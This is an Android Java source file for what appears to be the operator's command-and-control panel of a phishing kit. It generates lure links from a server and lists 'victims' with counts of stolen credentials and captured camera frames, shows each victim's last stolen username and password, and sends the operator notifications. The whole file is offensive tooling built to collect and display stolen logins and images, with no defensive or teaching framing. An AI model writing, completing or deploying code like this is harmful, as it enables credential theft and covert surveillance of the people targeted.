package com.panel.c2;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class MainActivity extends AppCompatActivity {
    private static final String SERVER = "https://your-server.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private LinearLayout listView;
    private TextView linkView;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.activity_main);

        linkView = findViewById(R.id.linkView);
        listView = findViewById(R.id.listView);

        findViewById(R.id.newLinkBtn).setOnClickListener(v -> generateLink());
        findViewById(R.id.refreshBtn).setOnClickListener(v -> loadVictims());

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this,
                    Manifest.permission.POST_NOTIFICATIONS)
                    != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(this,
                        new String[]{Manifest.permission.POST_NOTIFICATIONS}, 100);
            }
        }

        Intent svc = new Intent(this, NotifService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(svc);
        } else {
            startService(svc);
        }

        loadVictims();
    }

    private void generateLink() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/newlink");
                JSONObject j = new JSONObject(resp);
                String url = j.getString("url");
                ui.post(() -> linkView.setText("الرابط:\n" + url));
            } catch (Exception e) {
                ui.post(() -> linkView.setText("خطأ: " + e.getMessage()));
            }
        }).start();
    }

    private void loadVictims() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victims");
                JSONArray arr = new JSONArray(resp);
                ui.post(() -> renderVictims(arr));
            } catch (Exception e) {
                ui.post(() -> {
                    listView.removeAllViews();
                    TextView t = new TextView(this);
                    t.setText("خطأ: " + e.getMessage());
                    t.setTextColor(0xFFFF4444);
                    listView.addView(t);
                });
            }
        }).start();
    }

    private void renderVictims(JSONArray arr) {
        listView.removeAllViews();
        try {
            for (int i = 0; i < arr.length(); i++) {
                JSONObject v = arr.getJSONObject(i);
                String id = v.getString("id");
                int creds = v.getInt("credsCount");
                int frames = v.getInt("framesCount");

                LinearLayout card = new LinearLayout(this);
                card.setOrientation(LinearLayout.VERTICAL);
                card.setPadding(24, 24, 24, 24);
                card.setBackgroundColor(0xFF1C1C1E);

                LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                        LinearLayout.LayoutParams.MATCH_PARENT,
                        LinearLayout.LayoutParams.WRAP_CONTENT);
                lp.setMargins(0, 0, 0, 16);
                card.setLayoutParams(lp);

                TextView title = new TextView(this);
                title.setText("ID: " + id + "\nبيانات: " + creds + " | صور: " + frames);
                title.setTextColor(0xFFFFFFFF);
                title.setTextSize(15);
                card.addView(title);

                if (v.has("lastCred") && !v.isNull("lastCred")) {
                    TextView c = new TextView(this);
                    JSONObject lc = v.getJSONObject("lastCred");
                    c.setText("👤 " + lc.optString("u", "-") + "  🔑 " + lc.optString("p", "-"));
                    c.setTextColor(0xFFFFAA00);
                    c.setTextSize(13);
                    c.setPadding(0, 8, 0, 0);
                    card.addView(c);
                }

                Button open = new Button(this);
                open.setText("عرض الضحايا");
                open.setBackgroundColor(0xFF0A84FF);
                open.setTextColor(0xFFFFFFFF);
                open.setOnClickListener(x -> {
                    Intent i2 = new Intent(MainActivity.this, VictimActivity.class);
                    i2.putExtra("id", id);
                    startActivity(i2);
                });
                card.addView(open);

                listView.addView(card);
            }
        } catch (Exception e) { e.printStackTrace(); }
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        BufferedReader r = new BufferedReader(
                new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }
}